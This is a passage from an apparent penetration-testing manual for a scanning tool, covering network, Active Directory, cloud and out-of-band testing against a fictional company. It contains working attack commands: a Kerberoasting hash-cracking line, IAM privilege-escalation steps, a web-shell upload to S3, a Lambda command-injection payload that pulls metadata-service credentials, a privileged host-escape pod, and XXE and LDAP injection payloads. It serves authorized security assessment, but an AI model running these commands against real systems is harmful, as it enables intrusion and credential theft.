    10.0.1.50:445   CVE-2020-0796 (SMBGhost) - SMBv3
  
  HIGH (8):
    10.0.1.5:22     CVE-2023-38408 (OpenSSH) - OpenSSH 8.9p1
    10.0.1.15:25    CVE-2023-XXXX (Postfix) - Postfix 3.6.2
    10.0.1.50:3389  CVE-2019-0708 (BlueKeep) - RDP
    10.0.1.51:3389  CVE-2019-0708 (BlueKeep) - RDP
    10.0.1.52:3389  CVE-2019-0708 (BlueKeep) - RDP
    ...
  
  MEDIUM (15):
    Various: TLS 1.0/1.1 enabled, weak ciphers, info disclosure
  
  LOW (8):
    Missing security headers, version disclosure, etc.
```

---

## 9.6 Network Segmentation Analysis

### Firewall Rule Inference

```bash
enumerator network segment --target 10.0.0.0/16 --program 1 --db scanner.db
```

Output:
```
[green]Network segmentation analysis[/green]
  Subnets analyzed: 5
  Inferred firewall rules:
  
  DMZ (10.0.1.0/24) â†’ App (10.0.10.0/24):
    ALLOW: TCP 80,443,8080,8443 (from DMZ web to app)
    ALLOW: TCP 3306,5432 (from app to DB)
    DENY: All other (default deny)
  
  Mgmt (10.0.30.0/24) â†’ All:
    ALLOW: TCP 22, 5985, 5986 (SSH, WinRM)
    ALLOW: ICMP
    DENY: All other
  
  Corp (10.0.100.0/24) â†’ DMZ:
    ALLOW: TCP 80,443 (web access)
    DENY: All other
  
  [yellow]ISSUES[/yellow]:
    1. DMZ â†’ DB direct access (3306, 5432) - SHOULD go through App tier
    2. Mgmt â†’ Corp unrestricted - lateral movement path
    3. No egress filtering on any subnet
    4. SMB (445) accessible from Corp to DCs
```

---

## 9.7 SMB / Active Directory Enumeration

### SMB Share Enumeration

```bash
enumerator network smb --target 10.0.1.50-52 --program 1 --db scanner.db
```

Output:
```
[green]SMB enumeration complete[/green]
  Targets: 3 (10.0.1.50, 10.0.1.51, 10.0.1.52)
  Domain: EXAMPLECORP
  Forest: examplecorp.com
  
  Shares on 10.0.1.50 (DC01):
    ADMIN$       - Remote Admin (READ/WRITE)
    C$           - Default share (READ/WRITE)
    IPC$         - Remote IPC (READ)
    NETLOGON     - Logon scripts (READ)
    SYSVOL       - Group Policy (READ)
    BACKUPS      - **READ/WRITE - ANONYMOUS ACCESS!**
    HR_DATA      - READ (Domain Users)
    FINANCE      - READ (Finance Group)
    IT_SHARE     - READ/WRITE (IT Group)
  
  Null session: ENABLED on DC01
  SMB signing: NOT REQUIRED
  SMBv1: DISABLED (good)
```

### AD User/Group Enumeration

```bash
enumerator network ad --target 10.0.1.50 --program 1 --db scanner.db
```

Output:
```
[green]Active Directory enumeration[/green]
  Domain: EXAMPLECORP
  Users: 1,247
  Groups: 342
  Computers: 89
  GPOs: 156
  
  Interesting findings:
    [red]KRBTGT password last set: 2019-01-15 (5+ years!) - Golden Ticket risk[/red]
    [red]12 accounts with PasswordNotRequired[/red]
    [red]8 accounts with DontExpirePassword[/red]
    [red]3 admin accounts with no MFA[/red]
    [yellow]50+ service accounts with SPNs (Kerberoasting)[/yellow]
    [yellow]Group "Domain Admins" has 15 members (should be <5)[/yellow]
    [yellow]GPO "Default Domain Policy" - weak password policy (min 7 chars)[/yellow]
  
  Delegation:
    Unconstrained: 3 computers (web01, app02, db01)
    Constrained: 12 services
    Resource-based: 5
```

### Kerberoasting

```bash
enumerator network kerberoast --target 10.0.1.50 --program 1 --db scanner.db
```

Output:
```
[green]Kerberoasting complete[/green]
  SPNs found: 47
  Hashes extracted: 47
  
  Crackable (weak crypto):
    EXAMPLECORP/sql_svc - AES256 - $krb5tgs$23$...
    EXAMPLECORP/iis_svc - RC4 - $krb5tgs$23$...
    EXAMPLECORP/svc_backup - RC4 - $krb5tgs$23$...
    EXAMPLECORP/svc_monitor - AES128 - $krb5tgs$23$...
  
  Run hashcat:
    hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## 9.8 SNMP Enumeration

```bash
enumerator network snmp --target 10.0.1.100-102 --program 1 --db scanner.db
```

Output:
```
[green]SNMP enumeration complete[/green]
  Targets: 3 (VyOS routers)
  
  10.0.1.100 (Core Router):
    Community: public (READ) - DEFAULT!
    Community: private (READ/WRITE) - DEFAULT!
    System: VyOS 1.4-rolling-202308150020
    Interfaces: 12 (eth0-eth11)
    Routing: OSPF, BGP
    Config: Running config accessible via SNMP
  
  10.0.1.101 (Edge Router):
    Community: public (READ)
    Community: private (READ/WRITE)
    System: VyOS 1.3.6
    VPN: 3 IPsec tunnels (to AWS, Azure, Partner)
  
  10.0.1.102 (DMZ Router):
    Community: public (READ)
    Community: private (READ/WRITE)
    System: VyOS 1.3.6
    ACLs: 47 rules (readable via SNMP)
```

---

## 9.9 Lateral Movement Path Analysis

### Map Attack Paths

```bash
enumerator network paths --target 10.0.0.0/16 \
  --source 10.0.100.50 \
  --target-host 10.0.20.10 \
  --program 1 --db scanner.db
```

Output:
```
[green]Lateral movement paths from 10.0.100.50 (Corp workstation) to 10.0.20.10 (DB)[/green]
  Paths found: 4
  
  PATH 1 (HIGHEST RISK):
    10.0.100.50 (Corp)
      â†’ SMB (445) â†’ 10.0.1.50 (DC01) [Null session + BACKUPS share RW]
      â†’ DCSync â†’ Domain Admin hash
      â†’ Pass-the-hash â†’ 10.0.20.10 (DB) [Domain Admin has local admin]
  
  PATH 2:
    10.0.100.50 (Corp)
      â†’ RDP (3389) â†’ 10.0.1.51 (DC02) [BlueKeep vuln]
      â†’ SYSTEM shell â†’ Domain compromise
  
  PATH 3:
    10.0.100.50 (Corp)
      â†’ Web (443) â†’ 10.0.1.5 (DMZ Web) [Spring4Shell RCE]
      â†’ SSH (22) pivot â†’ 10.0.10.10 (App) [SSH key reuse]
      â†’ DB (3306) â†’ 10.0.20.10 (DB) [App has DB creds]
  
  PATH 4:
    10.0.100.50 (Corp)
      â†’ WinRM (5985) â†’ 10.0.1.52 (DC03) [Weak admin creds]
      â†’ DCOM â†’ 10.0.20.10 (DB)
```

---

## 9.10 Complete Network Assessment Workflow

```bash
#!/bin/bash
# network_assessment.sh

CIDR=10.0.0.0/16
PROGRAM=1
DB=scanner.db

echo "[+] Host discovery..."
enumerator network discover --target $CIDR --program $PROGRAM --db $DB

echo "[+] Port scanning..."
enumerator network scan --target $CIDR --program $PROGRAM --db $DB

echo "[+] Service enumeration..."
enumerator network services --target $CIDR --program $PROGRAM --db $DB

echo "[+] OS fingerprinting..."
enumerator network os --target $CIDR --program $PROGRAM --db $DB

echo "[+] Vulnerability scanning..."
enumerator network vuln --target $CIDR --program $PROGRAM --db $DB

echo "[+] Segmentation analysis..."
enumerator network segment --target $CIDR --program $PROGRAM --db $DB

echo "[+] SMB/AD enumeration..."
enumerator network smb --target 10.0.1.50-52 --program $PROGRAM --db $DB
enumerator network ad --target 10.0.1.50 --program $PROGRAM --db $DB
enumerator network kerberoast --target 10.0.1.50 --program $PROGRAM --db $DB

echo "[+] SNMP enumeration..."
enumerator network snmp --target 10.0.1.100-102 --program $PROGRAM --db $DB

echo "[+] Lateral movement paths..."
enumerator network paths --target $CIDR \
  --source 10.0.100.50 --target-host 10.0.20.10 \
  --program $PROGRAM --db $DB
```

---

## 9.11 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Start with `--rate 1000` for discovery, increase if network allows.

> **âš¡ Pro Tip**: `network paths` **requires credentials** for accurate AD mapping.

> **âš¡ Pro Tip**: Kerberoasting **yields offline cracks**. Save hashes for later.

> **âš ï¸ Gotcha**: SMB null sessions **may be blocked** by GPO. Test anyway.

> **âš ï¸ Gotcha**: SNMP default communities **often work** on network gear.

> **âš ï¸ Gotcha**: Network vuln scan **generates traffic**. Coordinate with blue team.

> **âš ï¸ Gotcha**: RDP BlueKeep **can crash hosts**. Use `--safe-checks` if available.

> **âš ï¸ Gotcha**: Segmentation analysis **infers rules** from port scans. Verify with network team.

> **ðŸ”— Handoff**: Chapter 10 (Cloud) consumes:
> - VPN endpoints from SNMP â†’ cloud connection testing
> - Public IPs from DMZ â†’ cloud asset correlation
> 
> Chapter 11 (Attack Paths) consumes:
> - Lateral movement paths â†’ graph edges
> - AD delegation â†’ privilege escalation chains
> - Network vulns â†’ initial access nodes
> - SMB shares â†’ data exfiltration paths


---

# Chapter 10: Cloud & OOB Testing

## Phase Overview

- **When**: Day 7-9 - After network layer (Chapter 9), parallel with attack paths (Chapter 11)
- **Prerequisites**: Cloud asset inventory (Chapter 2), network VPN endpoints (Chapter 9), API keys (Chapter 1)
- **Time**: 3-8 hours (depends on cloud footprint)
- **Deliverables**:
  - Cloud misconfiguration findings
  - IAM privilege escalation paths
  - Container/K8s security issues
  - Serverless function vulnerabilities
  - OOB interaction proofs (SSRF, DNS, SMTP)
  - Cloud-to-on-prem lateral movement

> **ðŸ”— Handoff**: Consumes Chapter 2 (cloud assets), Chapter 9 (VPN/cloud connectors). Feeds Chapter 11 (attack paths), Chapter 12 (findings).

---

## 10.1 Cloud Testing Quick Reference

| Provider | Command | Focus |
|----------|---------|-------|
| AWS | `cloud aws` | IAM, S3, EC2, Lambda, EKS, RDS |
| Azure | `cloud azure` | Entra ID, Storage, AKS, Functions |
| GCP | `cloud gcp` | IAM, Storage, GKE, Cloud Run |
| Kubernetes | `cloud k8s` | RBAC, admissions, network policies |
| Serverless | `cloud serverless` | Functions, API Gateway, permissions |
| OOB | `oob` | DNS, HTTP, SMTP, LDAP interactions |

---

## 10.2 AWS Security Assessment

### Configure AWS Credentials

```bash
# From Chapter 1 - API key management
enumerator config apikey add --name aws_assess --type aws \
  --key-id AKIAXXXXXXXXXXXXXXXX \
  --secret XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX \
  --region us-east-1

# Or use env vars
export AWS_ACCESS_KEY_ID=AKIAXXXXXXXXXXXXXXXX
export AWS_SECRET_ACCESS_KEY=XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
export AWS_DEFAULT_REGION=us-east-1
```

### Full AWS Scan

```bash
enumerator cloud aws --program 1 --db scanner.db
```

Output:
```
[green]AWS security assessment complete[/green]
  Account: 123456789012 (examplecorp-prod)
  Region: us-east-1 (also scanned: us-west-2, eu-west-1)
  Duration: 12m 34s
  
  FINDINGS SUMMARY:
    CRITICAL: 4
    HIGH: 12
    MEDIUM: 28
    LOW: 45
  
  CRITICAL FINDINGS:
    1. S3 Bucket "examplecorp-backups" - PUBLIC READ + WRITE
       - 2.3TB of database backups, source code, configs
       - No encryption, no versioning
    
    2. IAM Role "EC2-Instance-Role" - AdministratorAccess
       - Attached to 47 EC2 instances
       - Trust policy allows any EC2 in account
    
    3. Lambda "process-uploads" - Wildcard S3 permissions
       - s3:* on * - can read/write all buckets
       - Environment variables contain DB passwords
    
    4. EKS Cluster "prod-cluster" - Public endpoint, no auth
       - Kubernetes API publicly accessible
       - system:anonymous has cluster-admin
```

### Specific AWS Checks

```bash
# S3 bucket analysis
enumerator cloud aws s3 --program 1 --db scanner.db

# IAM analysis
enumerator cloud aws iam --program 1 --db scanner.db

# EC2 analysis
enumerator cloud aws ec2 --program 1 --db scanner.db

# Lambda analysis
enumerator cloud aws lambda --program 1 --db scanner.db

# EKS/K8s analysis
enumerator cloud aws eks --program 1 --db scanner.db

# RDS analysis
enumerator cloud aws rds --program 1 --db scanner.db
```

---

## 10.3 IAM Privilege Escalation

### Find Escalation Paths

```bash
enumerator cloud aws iam-escalate --program 1 --db scanner.db
```

Output:
```
[green]IAM privilege escalation analysis[/green]
  Principal: arn:aws:iam::123456789012:role/DeveloperRole
  Current permissions: PowerUserAccess (no IAM)
  
  ESCALATION PATHS FOUND: 3
  
  PATH 1 (CreateUser + AttachPolicy):
    1. iam:CreateUser â†’ create user "evil"
    2. iam:AttachUserPolicy â†’ attach AdministratorAccess
    3. iam:CreateAccessKey â†’ get keys for "evil"
    Result: FULL ADMIN
  
  PATH 2 (CreateRole + AssumeRole):
    1. iam:CreateRole â†’ role with admin trust policy
    2. iam:AttachRolePolicy â†’ attach AdministratorAccess
    3. sts:AssumeRole â†’ assume admin role
    Result: FULL ADMIN
  
  PATH 3 (PutUserPolicy inline):
    1. iam:PutUserPolicy â†’ add inline policy with "*"
    Result: FULL ADMIN
  
  [red]All 3 paths CONFIRMED exploitable[/red]
```

### Test Specific Escalation

```bash
# Test PATH 1
aws iam create-user --user-name test-escalation
aws iam attach-user-policy --user-name test-escalation --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam create-access-key --user-name test-escalation
# Cleanup
aws iam delete-access-key --user-name test-escalation --access-key-id AKIA...
aws iam detach-user-policy --user-name test-escalation --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam delete-user --user-name test-escalation
```

---

## 10.4 S3 Bucket Security

### Comprehensive S3 Audit

```bash
enumerator cloud aws s3 --detail --program 1 --db scanner.db
```

Key checks performed:
- Public read/write ACLs
- Bucket policies allowing `Principal: "*"`
- Missing encryption (SSE-S3, SSE-KMS)
- Missing versioning
- Missing logging
- Cross-account replication risks
- Object-level ACLs
- Pre-signed URL exposure

### S3 Exploitation

```bash
# List public bucket contents
aws s3 ls s3://examplecorp-backups --no-sign-request

# Download sensitive file
aws s3 cp s3://examplecorp-backups/prod-db-2024-01-15.sql.gz . --no-sign-request

# Upload malicious file (if write allowed)
aws s3 cp shell.php s3://examplecorp-backups/shell.php --no-sign-request

# Check for website hosting
aws s3 website s3://examplecorp-static --index-document index.html --error-document error.html
```

---

## 10.5 Lambda Function Analysis

### Lambda Security Review

```bash
enumerator cloud aws lambda --detail --program 1 --db scanner.db
```

Output:
```
[green]Lambda security analysis[/green]
  Functions analyzed: 34
  
  CRITICAL:
    process-uploads (Python 3.9)
      - Timeout: 15 min (max)
      - Memory: 3008 MB
      - Permissions: s3:* on *, dynamodb:* on *, rds:* on *
      - Env vars: DB_PASSWORD, API_KEY, JWT_SECRET
      - VPC: No (public internet access)
      - Layers: 3 (including custom with requests)
      - Code: Uses eval() on S3 event data
      - [red]RCE via S3 object key injection[/red]
  
  HIGH:
    resize-images (Node.js 18)
      - Permissions: s3:GetObject, s3:PutObject on all buckets
      - No input validation on image metadata
      - [yellow]Prototype pollution via EXIF[/yellow]
  
  MEDIUM:
    send-notifications (Python 3.9)
      - Permissions: sns:Publish on *
      - Env vars: SLACK_WEBHOOK, PAGERDUTY_KEY
      - [yellow]Secrets in environment variables[/yellow]
```

### Lambda Exploitation

```bash
# Invoke vulnerable Lambda with malicious payload
aws lambda invoke --function-name process-uploads \
  --payload '{"Records": [{"s3": {"bucket": {"name": "examplecorp-uploads"}, "object": {"key": "test$(curl http://169.254.169.254/latest/meta-data/iam/security-credentials/).jpg"}}}]}' \
  response.json

# Check response for metadata service exfiltration
cat response.json
```

---

## 10.6 EKS / Kubernetes Security

### EKS Cluster Assessment

```bash
enumerator cloud aws eks --program 1 --db scanner.db
```

Or for any K8s cluster:

```bash
enumerator cloud k8s --kubeconfig ~/.kube/config --program 1 --db scanner.db
```

Output:
```
[green]Kubernetes security assessment[/green]
  Cluster: prod-cluster (EKS 1.28)
  Nodes: 12 (mixed: 6x m5.large, 6x m5.xlarge)
  
  CRITICAL:
    - API server: Public endpoint, no IP restrictions
    - RBAC: system:anonymous bound to cluster-admin
    - PodSecurityPolicies: None (removed in 1.25+)
    - Admission controllers: Missing PodSecurity, NodeRestriction
  
  HIGH:
    - 3 pods running as root (nginx-ingress, monitoring, logging)
    - 2 pods with hostNetwork: true
    - 1 pod with hostPath: / (full node access)
    - Default service account automounted everywhere
    - No network policies (all pods can talk to all pods)
    - Secrets in environment variables (not mounted files)
  
  MEDIUM:
    - Resource limits missing on 23/47 containers
    - Liveness/readiness probes missing on 15/47
    - Image pull secrets not used (public images)
    - No RuntimeClass for gVisor/Kata
```

### K8s Exploitation

```bash
# Check anonymous access
kubectl --server=https://prod-cluster.eks.amazonaws.com \
  --insecure-skip-tls-verify \
  auth can-i '*' '*' --as=system:anonymous

# If yes, escalate
kubectl --server=https://prod-cluster.eks.amazonaws.com \
  --insecure-skip-tls-verify \
  --as=system:anonymous \
  create -f - <<EOF
apiVersion: v1
kind: Pod
metadata:
  name: privileged-pod
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: nsenter
    image: alpine
    command: ["/bin/sh", "-c", "nsenter -t 1 -m -u -n -i sh"]
    securityContext:
      privileged: true
EOF
```

---

## 10.7 Azure Security Assessment

### Configure Azure Credentials

```bash
enumerator config apikey add --name azure_assess --type azure \
  --tenant-id xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx \
  --client-id xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx \
  --client-secret XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX \
  --subscription-id xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx
```

### Full Azure Scan

```bash
enumerator cloud azure --program 1 --db scanner.db
```

Key checks:
- Entra ID (Azure AD) conditional access, MFA, PIM
- Storage accounts: public access, encryption, networking
- AKS: RBAC, network policies, add-ons
- Functions: auth level, networking, identity
- Key Vault: access policies, purge protection, logging
- Subscriptions: Owner/Contributor counts, custom roles

---

## 10.8 GCP Security Assessment

### Configure GCP Credentials

```bash
enumerator config apikey add --name gcp_assess --type gcp \
  --service-account-key /path/to/key.json \
  --project-id examplecorp-prod
```

### Full GCP Scan

```bash
enumerator cloud gcp --program 1 --db scanner.db
```

Key checks:
- IAM: primitive roles, service account keys, workload identity
- Storage: uniform bucket-level access, public access prevention
- GKE: workload identity, network policies, shielded nodes
- Cloud Run: ingress settings, invoker permissions
- Cloud Functions: auth, networking, secrets
- Organization policies: constraints, custom roles

---

## 10.9 Serverless Security (Cross-Provider)

### Function Security Testing

```bash
enumerator cloud serverless --target https://api.examplecorp.com \
  --provider aws --program 1 --db scanner.db
```

Checks:
- Event injection (S3, SQS, SNS, EventBridge, HTTP)
- IAM role permissions (least privilege)
- Environment variable secrets
- VPC configuration
- Concurrency limits
- Timeout settings
- Dependency vulnerabilities
- Code injection vectors

---

## 10.10 OOB (Out-of-Band) Interaction Testing

### OOB Server Setup

```bash
# Start OOB listener (built-in)
enumerator oob start --port 8080 --domain oob.examplecorp.com
```

Or use external:
```bash
# Interactsh (projectdiscovery)
interactsh-client -server oob.examplecorp.com -o interactions.json

# Burp Collaborator
# Configure in Burp Suite â†’ Collaborator
```

### SSRF with OOB

```bash
# Test SSRF via web app
curl "https://app.examplecorp.com/api/fetch?url=http://oob.examplecorp.com/ssrf-test-123"

# Test SSRF via file upload (XML, SVG, PDF)
# SVG with external entity
cat > ssrf.svg <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://oob.examplecorp.com/xxe-123">]>
<svg>&xxe;</svg>
EOF

# Test via parameter
curl -X POST https://app.examplecorp.com/api/import \
  -F "file=@ssrf.svg"
```

### DNS Exfiltration

```bash
# Subdomain brute force with OOB callback
for sub in admin test dev staging prod; do
  curl "https://app.examplecorp.com/api/check?domain=${sub}.oob.examplecorp.com"
done

# Check OOB logs for which subdomains exist
cat interactions.json
```

### SMTP/LDAP OOB

```bash
# Test SMTP injection
curl -X POST https://app.examplecorp.com/api/feedback \
  -d 'email=test@oob.examplecorp.com&message=test'

# Test LDAP injection (if app does LDAP lookups)
curl "https://app.examplecorp.com/api/user?uid=*)(cn=*))%00"
# If vulnerable, may trigger LDAP query to oob.examplecorp.com
```

### OOB Log Analysis

```bash
enumerator oob logs --since 1h --program 1 --db scanner.db
```

Output:
```
[green]OOB interactions captured[/green]
  Total: 23 interactions
  
  HTTP (15):
    2024-01-15 10:23:45  GET /ssrf-test-123  10.0.1.5 (nginx)
    2024-01-15 10:24:12  GET /xxe-123        10.0.1.15 (mail)
    2024-01-15 10:25:33  POST /callback      10.0.10.20 (app)
    ...
  
  DNS (7):
    2024-01-15 10:23:46  A     admin.oob.examplecorp.com  10.0.1.10
    2024-01-15 10:23:47  A     test.oob.examplecorp.com   10.0.1.10
    ...
  
  SMTP (1):
    2024-01-15 10:26:11  MAIL FROM: <test@oob.examplecorp.com>
  
  [red]CONFIRMED VULNERABILITIES[/red]:
    - SSRF on /api/fetch (nginx host)
    - XXE on /api/import (mail host)
    - DNS exfiltration via /api/check
```

---

## 10.11 Cloud-to-On-Prem Lateral Movement

### VPN/Direct Connect Analysis

```bash
# From Chapter 9 SNMP - VPN endpoints found
# Test cloud-to-on-prem via VPN

# AWS VPN
aws ec2 describe-vpn-connections --filters Name=state,Values=available

# Azure VPN
az network vnet-gateway list --query "[].{name:name, ip:ipConfigurations[0].publicIpAddress.id}"

# GCP VPN
gcloud compute vpn-tunnels list --filter="status:ESTABLISHED"
```

### Cloud Metadata Service SSRF

```bash
# AWS IMDSv2
curl -H "X-aws-ec2-metadata-token: $(curl -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Azure IMDS
curl -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

# GCP Metadata
curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

### Cross-Plane Privilege Escalation

```bash
# If compromised cloud has access to on-prem via VPN/Direct Connect
# Check for:
# 1. Cloud IAM roles that can manage on-prem AD (Azure AD Connect)
# 2. SSM/Run Command on hybrid instances
# 3. Arc-enabled servers with excessive permissions
# 4. Shared storage (EFS/FSx mounted on-prem)
```

---

## 10.12 Complete Cloud Assessment Workflow

```bash
#!/bin/bash
# cloud_assessment.sh

PROGRAM=1
DB=scanner.db

echo "[+] AWS assessment..."
enumerator cloud aws --program $PROGRAM --db $DB
enumerator cloud aws iam-escalate --program $PROGRAM --db $DB

echo "[+] Azure assessment..."
enumerator cloud azure --program $PROGRAM --db $DB

echo "[+] GCP assessment..."
enumerator cloud gcp --program $PROGRAM --db $DB

echo "[+] Kubernetes assessment..."
enumerator cloud k8s --kubeconfig ~/.kube/config --program $PROGRAM --db $DB

echo "[+] Serverless assessment..."
enumerator cloud serverless --target https://api.examplecorp.com --provider aws --program $PROGRAM --db $DB

echo "[+] OOB testing..."
enumerator oob start --port 8080 --domain oob.examplecorp.com
# Run SSRF/XXE tests manually or via browser automation
enumerator oob logs --since 2h --program $PROGRAM --db $DB
enumerator oob stop
```

---

## 10.13 Pro Tips & Gotchas

> **âš¡ Pro Tip**: Use **read-only credentials** for cloud assessments. Never use admin keys.

> **âš¡ Pro Tip**: OOB server **must be accessible** from target cloud VPC. Test connectivity first.

> **âš¡ Pro Tip**: Cloud scans **take time**. Run overnight for large accounts.

> **âš ï¸ Gotcha**: AWS IMDSv2 **requires token**. IMDSv1 is disabled by default now.

> **âš ï¸ Gotcha**: Azure/GCP metadata **different endpoints**. Use correct headers.

> **âš ï¸ Gotcha**: K8s anonymous access **often enabled** on managed clusters (EKS/AKS/GKE).

> **âš ï¸ Gotcha**: Serverless functions **may have VPC access** to internal resources.

> **âš ï¸ Gotcha**: OOB interactions **prove SSRF/XXE** but not always impact. Chain with Chapter 11.

> **ðŸ”— Handoff**: Chapter 11 (Attack Paths) consumes:
> - IAM escalation paths â†’ privilege escalation edges
> - S3 public buckets â†’ data exfiltration nodes
> - Lambda RCE â†’ initial access nodes
> - K8s cluster-admin â†’ lateral movement edges
> - OOB confirmations â†’ vulnerability validation
> - VPN/Direct Connect â†’ cloud-to-on-prem edges


---

# Chapter 11: Intelligence Correlation & Attack Paths

## Phase Overview

- **When**: Day 8-10 - After all technical testing complete (Chapters 2-10)
- **Prerequisites**: All findings in database, asset graph populated
- **Time**: 4-8 hours (analysis + visualization)
- **Deliverables**:
  - Attack path graphs (initial access â†’ crown jewels)
  - Risk-prioritized finding clusters
  - Threat model with MITRE ATT&CK mapping
  - Executive risk narrative
  - Remediation priority matrix

> **ðŸ”— Handoff**: Consumes ALL prior chapters. Feeds Chapter 12 (findings), Chapter 13 (automation).

---

## 11.1 Intelligence Correlation Quick Reference

| Task | Command | Input | Output |
|------|---------|-------|--------|
| Build asset graph | `graph build` | All assets | Graph DB |
| Find attack paths | `graph paths` | Source â†’ Target | Path list |
| Cluster findings | `intel cluster` | All findings | Clusters |
| MITRE mapping | `intel mitre` | Findings | ATT&CK matrix |
| Risk scoring | `intel risk` | Findings + context | Priority scores |
| Crown jewel analysis | `intel crown-jewel` | Assets + paths | Critical paths |
| Diff analysis | `intel diff` | Baseline â†’ Current | Changes |

---

## 11.2 Asset Graph Construction

### Build Unified Asset Graph

```bash
enumerator graph build --program 1 --db scanner.db
```

This consolidates:
- Passive DNS/SSL/CT assets (Chapter 2)
- Active scan hosts/services (Chapter 3)
- Web apps/endpoints/APIs (Chapter 4)
- Vulnerability findings (Chapter 5)
- Client-side surfaces (Chapter 6)
- Business logic endpoints (Chapter 7)
- Browser-discovered routes (Chapter 8)
- Network hosts/shares/AD (Chapter 9)
- Cloud resources (Chapter 10)

Output:
```
[green]Asset graph built[/green]
  Nodes: 2,847
  Edges: 12,394
  
  Node types:
    Host: 247
    Service: 1,234
    WebApp: 23
    Endpoint: 3,456
    API: 187
    CloudResource: 456
    User: 1,247
    Group: 342
    Share: 89
    Bucket: 34
    Function: 34
    Cluster: 3
    Namespace: 27
  
  Edge types:
    hosts_service: 1,234
    service_endpoint: 3,456
    endpoint_parameter: 12,340
    user_group: 4,567
    group_permission: 2,341
    share_host: 89
    cloud_identity: 456
    cluster_namespace: 27
    namespace_pod: 340
    vuln_asset: 1,876
```

### Visualize Graph

```bash
# Export for Gephi/Cytoscape
enumerator graph export --format graphml --output reports/graphs/asset_graph.graphml

# Export subgraph for specific analysis
enumerator graph export --format json \
  --filter 'type="Host" AND vuln_critical>0' \
  --output reports/graphs/critical_hosts.json
```

---

## 11.3 Attack Path Analysis

### Find Paths to Crown Jewels

```bash
# Define crown jewels
enumerator intel crown-jewel define \
  --name "Production Database" \
  --assets "10.0.20.10,prod-db.examplecorp.com,arn:aws:rds:..." \
  --program 1 --db scanner.db

enumerator intel crown-jewel define \
  --name "Domain Controller" \
  --assets "10.0.1.50,10.0.1.51,10.0.1.52" \
  --program 1 --db scanner.db

enumerator intel crown-jewel define \
  --name "Source Code Repos" \
  --assets "github.examplecorp.com,gitlab.examplecorp.com" \
  --program 1 --db scanner.db
```

### Compute Attack Paths

```bash
enumerator graph paths \
  --source "Internet" \
  --target "Crown Jewel: Production Database" \
  --max-depth 6 \
  --program 1 --db scanner.db
```

Output:
```
[green]Attack paths to Production Database[/green]
  Paths found: 7 (showing top 3 by risk)
  
  PATH 1 - RISK: 9.8/10 (CRITICAL)
    Internet
      â†’ SSRF on app.examplecorp.com (Ch5: ssrf-metadata)
      â†’ AWS Metadata Service (169.254.169.254)
      â†’ IAM Role "EC2-Instance-Role" (Ch10: AdministratorAccess)
      â†’ RDS DescribeDBInstances â†’ prod-db identifier
      â†’ RDS ModifyDBInstance â†’ PubliclyAccessible=true
      â†’ Internet â†’ prod-db:3306 (no auth required)
      â†’ Database dump
  
  PATH 2 - RISK: 9.2/10 (CRITICAL)
    Internet
      â†’ Spring4Shell on 10.0.1.5:8080 (Ch9: CVE-2022-22965)
      â†’ RCE as tomcat user
      â†’ SSH key reuse â†’ 10.0.10.10 (App server)
      â†’ Config file â†’ DB credentials
      â†’ Direct DB connection â†’ prod-db:3306
  
  PATH 3 - RISK: 8.7/10 (HIGH)
    Internet
      â†’ Phishing â†’ Corp user credentials
      â†’ VPN access (10.0.100.0/24)
      â†’ SMB null session â†’ DC01 BACKUPS share (Ch9)
      â†’ NTDS.dit extraction â†’ Domain Admin hash
      â†’ DCSync â†’ All domain hashes
      â†’ Pass-the-hash â†’ 10.0.20.10 (DB server, Domain Admin local admin)
```

### Path from Specific Source

```bash
# From compromised Lambda
enumerator graph paths \
  --source "Lambda: process-uploads" \
  --target "Crown Jewel: Production Database" \
  --program 1 --db scanner.db
```

---

## 11.4 Finding Clustering & Correlation

### Cluster Related Findings

```bash
enumerator intel cluster --program 1 --db scanner.db
```

Output:
```
[green]Finding clusters[/green]
  Total findings: 187
  Clusters: 12
  
  CLUSTER 1: "AWS Identity Crisis" (14 findings)
    - IAM Role with AdminAccess (CRITICAL)
    - Lambda with wildcard S3 (CRITICAL)
    - EKS anonymous cluster-admin (CRITICAL)
    - 5 S3 buckets public (HIGH)
    - 3 IAM users with old keys (MEDIUM)
    - 2 CloudTrail disabled (MEDIUM)
    Root cause: Excessive permissions, no permission boundaries
    Remediation: Implement least privilege, permission boundaries, CIEM
  
  CLUSTER 2: "Windows Domain Compromise" (11 findings)
    - SMB null session (CRITICAL)
    - KRBTGT old password (CRITICAL)
    - BlueKeep on 3 DCs (HIGH)
    - Kerberoastable accounts (HIGH)
    - No MFA on admins (HIGH)
    - Weak password policy (MEDIUM)
    Root cause: Legacy AD hygiene, no tiered administration
    Remediation: Tiered admin, KRBTGT rotation, MFA, disable SMBv1/null
  
  CLUSTER 3: "Web Application Injection Chain" (9 findings)
    - SSRF â†’ Metadata (CRITICAL)
    - SQLi on /api/search (HIGH)
    - DOM XSS on /search (HIGH)
    - Prototype pollution (MEDIUM)
    - CSP bypass (MEDIUM)
    - IDOR on /api/users/{id} (MEDIUM)
    Root cause: Input validation missing, no WAF
    Remediation: Input validation, WAF, CSP hardening, parameterized queries
  
  CLUSTER 4: "Supply Chain Risks" (7 findings)
    - Lodash prototype pollution (HIGH)
    - Axios SSRF (MEDIUM)
    - 3 typosquat packages (MEDIUM)
    - 2 compromised maintainers (MEDIUM)
    Root cause: No SCA, no lockfile verification
    Remediation: SCA in CI, lockfile verification, private registry
```

---

## 11.5 MITRE ATT&CK Mapping

### Map Findings to ATT&CK

```bash
enumerator intel mitre --program 1 --db scanner.db --format matrix
```

Output:
```
[green]MITRE ATT&CK Mapping[/green]
